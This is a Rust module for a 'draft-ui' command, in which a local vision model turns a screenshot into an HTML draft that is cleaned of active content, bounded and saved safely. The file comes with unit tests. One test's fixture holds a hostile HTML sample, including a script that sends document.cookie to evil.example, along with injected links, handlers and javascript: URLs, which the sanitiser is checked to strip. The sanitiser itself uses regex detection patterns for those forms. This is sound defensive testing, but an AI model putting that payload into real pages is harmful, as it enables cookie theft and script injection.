//! File: claude-rust/core/src/ui_draft.rs
//!
//! Purpose: NTI-98 (docs/roadmap/NATIVE-TOOLS-INTEGRATION-PLAN.md), follow-up of the NTI-67 study. "Draft UI from
//! screenshot": a native NEXUS vision model looks at a PNG screenshot and writes one self-contained HTML page that
//! reproduces it. The answer is saved as a DRAFT file the person reviews; NEXUS never opens, renders or runs it.
//! `nexus draft-ui SHOT.png --model M.nexus` calls it.
//!
//! What the study (docs/research/nti67-screenshot-to-ui-study.md) found and this module answers:
//!  - one page of five failed by a greedy repetition loop (one CSS rule repeated until the token cap): the call
//!    adds a repetition penalty and the answer goes through [`stop_repetition`], which cuts the loop and closes the
//!    page, so a looping answer still yields the part written before the loop (and is flagged `loop_stopped`);
//!  - the layout score was uninformative: fixed in the study harness (`scripts/research/nti67_screenshot_to_code.py`,
//!    ink-map overlap over non-background pixels).
//!
//! Inputs and trust boundaries: the screenshot is the person's own file (PNG magic and size checked here, decoded by
//! the runtime's bounded in-tree PNG decoder); the model's answer is UNTRUSTED text (a screenshot can contain text
//! that tries to steer the model: OWASP LLM01/LLM02). The answer is only parsed as text, capped ([`MAX_HTML`]),
//! made inactive by [`make_inert`] (script, iframe, object, embed, link, base and meta refresh elements removed, `on*`
//! handlers and `javascript:` URLs removed, external `http(s)://` and `//` references removed from src/href/action/
//! `url()`), and written to a new file with a fixed name pattern, owner-only mode, never overwriting (CWE-79, CWE-94,
//! CWE-918, CWE-22, CWE-73). The runtime is started with an argument list, no shell, with a time limit (CWE-78,
//! CWE-400). Nothing is logged and no prompt text or screenshot content is stored besides the draft (CWE-532).
//!
//! Dependencies: serde_json and regex (both already workspace dependencies); the `nexus-runtime` binary.

use std::fs::OpenOptions;
use std::io::{Read, Write};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::time::{Duration, Instant};

use serde_json::Value;

/// The most HTML kept from one answer (64 KiB), like the study harness.
pub const MAX_HTML: usize = 64 * 1024;
/// The biggest screenshot accepted (8 MiB).
pub const MAX_PNG_BYTES: u64 = 8 * 1024 * 1024;
/// A block of lines that repeats this many times in a row is a loop.
pub const LOOP_REPEATS: usize = 5;
/// The longest block (in lines) that is checked for looping.
const MAX_PERIOD: usize = 6;
/// Penalty passed to the runtime (1.0 = off); 1.15 is mild enough to keep HTML tags and CSS properties usable.
pub const REPETITION_PENALTY: &str = "1.15";
/// The fixed request text.
pub const PROMPT: &str =
    "Look at this screenshot of a web page. Write one self-contained HTML file with inline CSS that \
reproduces it as closely as you can: same text, same layout, same colours. No JavaScript, no images, no external \
resources. Answer with the HTML only.";

/// What [`draft`] returns.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Draft {
    /// The saved file.
    pub path: PathBuf,
    /// Bytes written.
    pub bytes: usize,
    /// True when a repetition loop was cut.
    pub loop_stopped: bool,
    /// Active parts removed by [`make_inert`].
    pub removed: usize,
}

/// Finds the first looping block of lines and cuts the text there.
///
/// A loop is a block of 1..=6 non-blank lines (compared after trimming) repeated at least [`LOOP_REPEATS`] times in
/// a row. The text up to and including ONE copy of the block is kept. Returns the text and whether a loop was cut.
/// Security: bounded work (lines x period, CWE-400); never panics on odd input (char boundaries are line breaks).
pub fn stop_repetition(text: &str) -> (String, bool) {
    // Keep each non-blank line with its end offset in `text`.
    let mut lines: Vec<(&str, usize)> = Vec::new();
    let mut pos = 0usize;
    for raw in text.split_inclusive('\n') {
        pos += raw.len();
        let t = raw.trim();
        if !t.is_empty() {
            lines.push((t, pos));
        }
    }
    for start in 0..lines.len() {
        for period in 1..=MAX_PERIOD {
            if start + period * LOOP_REPEATS > lines.len() {
                break;
            }
            let block = &lines[start..start + period];
            let looping = (1..LOOP_REPEATS).all(|k| (0..period).all(|j| lines[start + k * period + j].0 == block[j].0));
            if looping {
                // Keep the first copy of the block only.
                let end = lines[start + period - 1].1;
                return (text[..end].to_string(), true);
            }
        }
    }
    (text.to_string(), false)
}

/// Pulls the HTML document out of a model answer (code fence or bare), capped at [`MAX_HTML`] bytes.
pub fn extract_html(answer: &str) -> String {
    let fenced = regex::Regex::new(r"(?is)```(?:html)?[ \t]*\r?\n(.*?)```")
        .ok()
        .and_then(|re| re.captures(answer))
        .map(|c| c[1].to_string());
    let body = fenced.unwrap_or_else(|| {
        // An unterminated fence (the model ran into the token cap): take everything after the opening fence.
        match answer.find("```") {
            Some(i) => answer[i + 3..]
                .trim_start_matches(|c: char| c.is_ascii_alphabetic())
                .to_string(),
            None => answer.to_string(),
        }
    });
    let lower = body.to_ascii_lowercase();
    let start = lower.find("<!doctype").or_else(|| lower.find("<html")).unwrap_or(0);
    let mut out = body[start..].to_string();
    if out.len() > MAX_HTML {
        let mut cut = MAX_HTML;
        while !out.is_char_boundary(cut) {
            cut -= 1;
        }
        out.truncate(cut);
    }
    out
}

/// Closes a page that was cut (by a loop, the token cap or a stop string): drops a trailing half-written tag and
/// adds the missing `</body>` and `</html>`.
pub fn close_page(html: &str) -> String {
    let mut s = html.trim_end().to_string();
    // A half-written tag at the end ("<div cla") would swallow the closing tags.
    if let Some(i) = s.rfind('<') {
        if !s[i..].contains('>') {
            s.truncate(i);
        }
    }
    let lower = s.to_ascii_lowercase();
    if !lower.contains("</body>") {
        s.push_str("\n</body>");
    }
    if !lower.contains("</html>") {
        s.push_str("\n</html>");
    }
    s.push('\n');
    s
}

/// Removes everything active from untrusted HTML so the saved draft cannot run code or call out when opened.
/// Returns the cleaned HTML and the number of parts removed. Draft pages are meant to be READ and edited; the person
/// adds scripts and links back on purpose.
pub fn make_inert(html: &str) -> (String, usize) {
    let mut n = 0usize;
    let mut s = html.to_string();
    // Container elements with their content, then lone (void) tags.
    let container = r"(?is)<\s*(script|iframe|object|embed)[^>]*>.*?<\s*/\s*(?:script|iframe|object|embed)\s*>";
    let lone = r"(?is)<\s*(?:script|iframe|object|embed|link|base|meta\s+[^>]*http-equiv\s*=\s*[\x22']?refresh)[^>]*>";
    let handlers = r#"(?is)\s+on[a-z]+\s*=\s*(?:"[^"]*"|'[^']*'|[^\s>]+)"#;
    let js_url = r#"(?is)(\b(?:src|href|action|formaction|data|poster|xlink:href)\s*=\s*)(?:"\s*(?:javascript|vbscript|data)\s*:[^"]*"|'\s*(?:javascript|vbscript|data)\s*:[^']*')"#;
    let external = r#"(?is)(\b(?:src|href|action|formaction|poster|srcset)\s*=\s*)(?:"\s*(?:https?:)?//[^"]*"|'\s*(?:https?:)?//[^']*')"#;
    let css_url = r#"(?is)url\(\s*[\x22']?\s*(?:https?:)?//[^)]*\)"#;
    let css_import = r#"(?is)@import[^;]*;"#;
    for (pat, repl) in [
        (container, ""),
        (lone, ""),
        (handlers, ""),
        (js_url, "${1}\"#\""),
        (external, "${1}\"#\""),
        (css_url, "none"),
        (css_import, ""),
    ] {
        if let Ok(re) = regex::Regex::new(pat) {
            n += re.find_iter(&s).count();
            s = re.replace_all(&s, repl).into_owned();
        }
    }
    (s, n)
}

/// Checks the screenshot file: a regular file, at most [`MAX_PNG_BYTES`], starting with the PNG signature.
/// Security: refuses anything else before the runtime sees it (CWE-434, CWE-400).
pub fn check_png(path: &Path) -> Result<(), String> {
    let meta = std::fs::metadata(path).map_err(|_| "The screenshot file cannot be read.".to_string())?;
    if !meta.is_file() {
        return Err("The screenshot is not a regular file.".into());
    }
    if meta.len() > MAX_PNG_BYTES {
        return Err("The screenshot is larger than 8 MiB.".into());
    }
    let mut head = [0u8; 8];
    let mut f = std::fs::File::open(path).map_err(|_| "The screenshot file cannot be read.".to_string())?;
    f.read_exact(&mut head)
        .map_err(|_| "The screenshot is not a PNG picture.".to_string())?;
    if head != [0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a] {
        return Err("The screenshot is not a PNG picture.".into());
    }
    Ok(())
}

/// The runtime command line (argument list, never a shell): greedy, repetition penalty on, stop at the end of the
/// page, JSON result.
pub fn runtime_argv(model: &Path, png: &Path, max_tokens: usize) -> Vec<String> {
    let mut v = vec!["run".to_string(), model.display().to_string()];
    for (k, val) in [
        ("--image", png.display().to_string()),
        ("--prompt", PROMPT.to_string()),
        ("--max-tokens", max_tokens.to_string()),
        ("--temp", "0".to_string()),
        ("--repetition-penalty", REPETITION_PENALTY.to_string()),
        ("--stop", "</html>".to_string()),
    ] {
        v.push(k.to_string());
        v.push(val);
    }
    v.push("--json".to_string());
    v
}

/// Turns a model answer into the text of a draft: extract, cut loops, close the page, make it inert.
/// Returns (html, loop_stopped, removed).
pub fn clean_answer(answer: &str) -> (String, bool, usize) {
    let html = extract_html(answer);
    let (html, looped) = stop_repetition(&html);
    let cut = looped || !html.to_ascii_lowercase().contains("</html>");
    let html = if cut { close_page(&html) } else { html };
    let (html, removed) = make_inert(&html);
    (html, looped, removed)
}

/// The banner that goes into every draft (after the doctype, so the page keeps standards mode).
const BANNER: &str = "<!-- NEXUS DRAFT: written by a model from a screenshot. Review and edit it before use. NEXUS never runs it. Scripts, frames and external links were removed. -->";

/// Saves a draft as `<dir>/ui-draft-<ms>-<n>.draft.html`: a new file (never overwrites), owner-only on Unix.
/// Security: the name is built here (no model text in it, CWE-22); `create_new` refuses an existing file or a
/// planted link (CWE-59, CWE-73).
pub fn save_draft(dir: &Path, html: &str) -> Result<PathBuf, String> {
    if !dir.is_dir() {
        return Err("The output folder does not exist.".into());
    }
    let ms = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_millis())
        .unwrap_or(0);
    let body = match html
        .find('>')
        .filter(|_| html.trim_start().to_ascii_lowercase().starts_with("<!doctype"))
    {
        Some(i) => format!("{}\n{BANNER}\n{}", &html[..=i], html[i + 1..].trim_start_matches('\n')),
        None => format!("{BANNER}\n{html}"),
    };
    for n in 0..100u32 {
        let path = dir.join(format!("ui-draft-{ms}-{n}.draft.html"));
        let mut o = OpenOptions::new();
        o.write(true).create_new(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt;
            o.mode(0o600);
        }
        match o.open(&path) {
            Ok(mut f) => {
                f.write_all(body.as_bytes())
                    .map_err(|_| "The draft could not be written.".to_string())?;
                return Ok(path);
            }
            Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => continue,
            Err(_) => return Err("The draft could not be created.".into()),
        }
    }
    Err("The draft could not be created.".into())
}

/// Runs the runtime on one screenshot and returns the model's raw answer text.
/// Preconditions: `runtime` is the `nexus-runtime` binary. Errors: start failure, non-zero exit, timeout.
pub fn ask_runtime(
    runtime: &Path,
    model: &Path,
    png: &Path,
    max_tokens: usize,
    timeout: Duration,
) -> Result<String, String> {
    // SECURITY: argument list, no shell (CWE-78); output is read after exit and capped; bounded time (CWE-400).
    let mut child = Command::new(runtime)
        .args(runtime_argv(model, png, max_tokens))
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .map_err(|_| "The runtime could not be started.".to_string())?;
    let mut stdout = child.stdout.take().ok_or("The runtime gave no output.")?;
    let reader = std::thread::spawn(move || {
        let mut buf = Vec::new();
        let _ = (&mut stdout).take(4 * 1024 * 1024).read_to_end(&mut buf);
        buf
    });
    let t0 = Instant::now();
    let status = loop {
        match child.try_wait() {
            Ok(Some(s)) => break s,
            Ok(None) if t0.elapsed() > timeout => {
                let _ = child.kill();
                let _ = child.wait();
                return Err("The model took too long and was stopped.".into());
            }
            Ok(None) => std::thread::sleep(Duration::from_millis(100)),
            Err(_) => return Err("The runtime could not be watched.".into()),
        }
    };
    let out = reader.join().unwrap_or_default();
    if !status.success() {
        return Err("The runtime failed (is this a vision model?).".into());
    }
    let text = String::from_utf8_lossy(&out).into_owned();
    Ok(serde_json::from_str::<Value>(&text)
        .ok()
        .and_then(|v| v.get("text").and_then(Value::as_str).map(str::to_owned))
        .unwrap_or(text))
}

/// The whole action: check the picture, ask the model, clean the answer, save the draft.
pub fn draft(
    runtime: &Path,
    model: &Path,
    png: &Path,
    out_dir: &Path,
    max_tokens: usize,
    timeout: Duration,
) -> Result<Draft, String> {
    check_png(png)?;
    let answer = ask_runtime(runtime, model, png, max_tokens, timeout)?;
    let (html, loop_stopped, removed) = clean_answer(&answer);
    if !html.to_ascii_lowercase().contains("<body") && !html.to_ascii_lowercase().contains("<h") && html.len() < 40 {
        return Err("The model did not write a page.".into());
    }
    let path = save_draft(out_dir, &html)?;
    Ok(Draft {
        path,
        bytes: html.len(),
        loop_stopped,
        removed,
    })
}

/// `nexus draft-ui SHOT.png --model M.nexus [--runtime BIN] [--out DIR] [--max-tokens N] [--timeout SECS]`.
/// Exit codes: 0 saved, 1 failed, 2 bad arguments.
pub fn cli_main(args: &[String]) -> u8 {
    const USAGE: &str = "usage: nexus draft-ui SHOT.png --model M.nexus [--runtime BIN] [--out DIR] [--max-tokens N] [--timeout SECS]\n\
Writes a DRAFT page (ui-draft-*.draft.html) from a screenshot with a native vision model. The draft is never run;\n\
scripts, frames and external links are removed. Review it before use.\n";
    let (mut png, mut model, mut runtime, mut out) = (None, None, None, None::<PathBuf>);
    let (mut max_tokens, mut secs) = (1200usize, 3600u64);
    let mut it = args.iter();
    while let Some(a) = it.next() {
        let mut val = |n: &str| it.next().cloned().ok_or_else(|| format!("{n} needs a value"));
        let r: Result<(), String> = match a.as_str() {
            "-h" | "--help" => {
                print!("{USAGE}");
                return 0;
            }
            "--model" => val(a).map(|v| model = Some(PathBuf::from(v))),
            "--runtime" => val(a).map(|v| runtime = Some(PathBuf::from(v))),
            "--out" => val(a).map(|v| out = Some(PathBuf::from(v))),
            "--max-tokens" => val(a)
                .and_then(|v| v.parse().map_err(|_| "--max-tokens must be a number".to_string()))
                .and_then(|n: usize| {
                    if (16..=4096).contains(&n) {
                        max_tokens = n;
                        Ok(())
                    } else {
                        Err("--max-tokens must be 16..4096".to_string())
                    }
                }),
            "--timeout" => val(a)
                .and_then(|v| v.parse().map_err(|_| "--timeout must be a number".to_string()))
                .and_then(|n: u64| {
                    if (10..=86_400).contains(&n) {
                        secs = n;
                        Ok(())
                    } else {
                        Err("--timeout must be 10..86400".to_string())
                    }
                }),
            s if !s.starts_with('-') && png.is_none() => {
                png = Some(PathBuf::from(s));
                Ok(())
            }
            other => Err(format!("unknown option {other}")),
        };
        if let Err(e) = r {
            eprintln!("nexus draft-ui: {e}");
            return 2;
        }
    }
    let (Some(png), Some(model)) = (png, model) else {
        eprint!("{USAGE}");
        return 2;
    };
    let runtime = runtime.or_else(|| {
        let exe = std::env::current_exe().ok()?;
        let name = if cfg!(windows) {
            "nexus-runtime.exe"
        } else {
            "nexus-runtime"
        };
        let c = exe.parent()?.join(name);
        c.is_file().then_some(c)
    });
    let Some(runtime) = runtime else {
        eprintln!("nexus draft-ui: nexus-runtime not found next to nexus; pass --runtime BIN");
        return 2;
    };
    let out = out.unwrap_or_else(|| std::env::current_dir().unwrap_or_else(|_| PathBuf::from(".")));
    match draft(&runtime, &model, &png, &out, max_tokens, Duration::from_secs(secs)) {
        Ok(d) => {
            println!(
                "draft saved: {} ({} bytes{}{})",
                d.path.display(),
                d.bytes,
                if d.loop_stopped {
                    ", a repetition loop was cut"
                } else {
                    ""
                },
                if d.removed > 0 {
                    format!(", {} active part(s) removed", d.removed)
                } else {
                    String::new()
                }
            );
            0
        }
        Err(e) => {
            eprintln!("nexus draft-ui: {e}");
            1
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn tmp(name: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("ui-draft-test-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        d
    }

    #[test]
    fn a_looping_answer_is_cut_after_one_copy_and_closed() {
        let mut a = String::from("<!DOCTYPE html>\n<html><head><style>\nbody { margin: 0; }\n");
        for _ in 0..40 {
            a.push_str(".card { padding: 8px; }\n.card h2 { color: #333; }\n");
        }
        let (cut, looped) = stop_repetition(&a);
        assert!(looped);
        assert_eq!(cut.matches(".card { padding: 8px; }").count(), 1);
        assert!(cut.contains("body { margin: 0; }"));
        let (html, looped, _) = clean_answer(&a);
        assert!(looped && html.contains("</html>") && html.len() < a.len() / 4);
    }

    #[test]
    fn normal_pages_and_short_repeats_are_not_cut() {
        let page = "<!DOCTYPE html>\n<html><body>\n<li>a</li>\n<li>b</li>\n<li>c</li>\n<li>d</li>\n<li>e</li>\n</body></html>\n";
        assert_eq!(stop_repetition(page), (page.to_string(), false));
        // Four repeats of one line stay below the limit.
        let four = "x\n<td>1</td>\n<td>1</td>\n<td>1</td>\n<td>1</td>\ny\n";
        assert!(!stop_repetition(four).1);
        let five = "x\n<td>1</td>\n<td>1</td>\n<td>1</td>\n<td>1</td>\n<td>1</td>\ny\n";
        assert!(stop_repetition(five).1);
    }

    #[test]
    fn extract_takes_the_fenced_page_or_an_unterminated_fence() {
        let a = "Sure!\n```html\n<!DOCTYPE html><html><body>hi</body></html>\n```\nDone.";
        assert!(extract_html(a).starts_with("<!DOCTYPE html>") && !extract_html(a).contains("Done"));
        let cut = "```html\n<html><body><p>hi";
        assert!(extract_html(cut).starts_with("<html>"));
        assert!(extract_html(&"a".repeat(MAX_HTML * 2)).len() <= MAX_HTML);
        assert_eq!(close_page("<html><body><div cla"), "<html><body>\n</body>\n</html>\n");
    }

    #[test]
    fn hostile_answers_are_made_inert() {
        let evil = concat!(
            "<!DOCTYPE html><html><head><link rel=stylesheet href=\"https://evil.example/a.css\">",
            "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example\"><base href=\"https://evil.example/\">",
            "<style>@import url(https://evil.example/x.css); body{background:url(//evil.example/b.png)}</style>",
            "<script>fetch('https://evil.example/?c='+document.cookie)</script></head><body onload=\"steal()\">",
            "<img src=\"https://evil.example/p.png\" onerror='x()'><a href=\"javascript:alert(1)\">x</a>",
            "<iframe src=\"https://evil.example\"></iframe><object data=\"x\"></object><embed src=\"y\">",
            "<form action=\"//evil.example/post\"><button>Go</button></form><p>Visible text</p></body></html>"
        );
        let (html, removed) = make_inert(evil);
        let l = html.to_ascii_lowercase();
        for bad in [
            "evil.example",
            "<script",
            "<iframe",
            "<object",
            "<embed",
            "<link",
            "<base",
            "onload",
            "onerror",
            "javascript:",
            "refresh",
            "@import",
        ] {
            assert!(!l.contains(bad), "{bad} survived: {html}");
        }
        assert!(html.contains("Visible text") && html.contains("<button>Go</button>"));
        assert!(removed >= 10, "{removed}");
        // Plain local pages are untouched.
        let ok = "<html><body><a href=\"#top\">up</a><img src=\"logo.png\"></body></html>";
        assert_eq!(make_inert(ok), (ok.to_string(), 0));
    }

    #[test]
    fn drafts_are_new_files_with_a_banner_and_owner_only() {
        let d = tmp("save");
        let p1 = save_draft(&d, "<!DOCTYPE html>\n<html><body>a</body></html>\n").unwrap();
        let p2 = save_draft(&d, "<html><body>b</body></html>\n").unwrap();
        assert_ne!(p1, p2);
        let t = std::fs::read_to_string(&p1).unwrap();
        assert!(t.starts_with("<!DOCTYPE html>\n<!-- NEXUS DRAFT"));
        assert!(std::fs::read_to_string(&p2).unwrap().starts_with("<!-- NEXUS DRAFT"));
        assert!(p1.file_name().unwrap().to_string_lossy().ends_with(".draft.html"));
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(std::fs::metadata(&p1).unwrap().permissions().mode() & 0o777, 0o600);
        }
        assert!(save_draft(&d.join("missing"), "x").is_err());
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn screenshots_must_be_small_real_pngs() {
        let d = tmp("png");
        let good = d.join("a.png");
        std::fs::write(&good, [0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a, 0, 0]).unwrap();
        assert!(check_png(&good).is_ok());
        let fake = d.join("b.png");
        std::fs::write(&fake, b"<html>not a png</html>").unwrap();
        assert!(check_png(&fake).is_err());
        assert!(check_png(&d).is_err());
        assert!(check_png(&d.join("none.png")).is_err());
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn the_runtime_gets_an_argument_list_with_the_loop_guards() {
        let v = runtime_argv(Path::new("m.nexus"), Path::new("s.png"), 1200);
        assert_eq!(v[0], "run");
        let at = |k: &str| v.iter().position(|x| x == k).map(|i| v[i + 1].clone());
        assert_eq!(at("--repetition-penalty").as_deref(), Some(REPETITION_PENALTY));
        assert_eq!(at("--stop").as_deref(), Some("</html>"));
        assert_eq!(at("--max-tokens").as_deref(), Some("1200"));
        assert!(v.contains(&"--json".to_string()));
    }

    /// Unix only: the stand-in program is a shell script. No Windows test covers this yet.
    #[cfg(unix)]
    #[test]
    fn a_fake_runtime_makes_a_draft_end_to_end_and_a_slow_one_is_stopped() {
        use std::os::unix::fs::PermissionsExt;
        let d = tmp("e2e");
        let png = d.join("s.png");
        std::fs::write(&png, [0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a]).unwrap();
        let fake = d.join("rt.sh");
        let answer = "<!DOCTYPE html>\\\\n<html><body><h1>Hi</h1><script>x()</script>\\\\n<p>a</p>\\\\n<p>a</p>\\\\n<p>a</p>\\\\n<p>a</p>\\\\n<p>a</p>\\\\n<p>a</p>\\\\n";
        std::fs::write(&fake, format!("#!/bin/sh\nprintf '{{\"text\":\"{answer}\"}}'\n")).unwrap();
        std::fs::set_permissions(&fake, std::fs::Permissions::from_mode(0o755)).unwrap();
        let out = d.join("out");
        std::fs::create_dir(&out).unwrap();
        let r = draft(&fake, Path::new("m.nexus"), &png, &out, 100, Duration::from_secs(20)).unwrap();
        assert!(r.loop_stopped && r.removed >= 1);
        let t = std::fs::read_to_string(&r.path).unwrap();
        assert!(t.contains("<h1>Hi</h1>") && !t.contains("<script") && t.trim_end().ends_with("</html>"));
        let slow = d.join("slow.sh");
        std::fs::write(&slow, "#!/bin/sh\nsleep 30\n").unwrap();
        std::fs::set_permissions(&slow, std::fs::Permissions::from_mode(0o755)).unwrap();
        let t0 = Instant::now();
        assert!(draft(&slow, Path::new("m.nexus"), &png, &out, 100, Duration::from_millis(500)).is_err());
        assert!(t0.elapsed() < Duration::from_secs(10));
        let _ = std::fs::remove_dir_all(&d);
    }
}
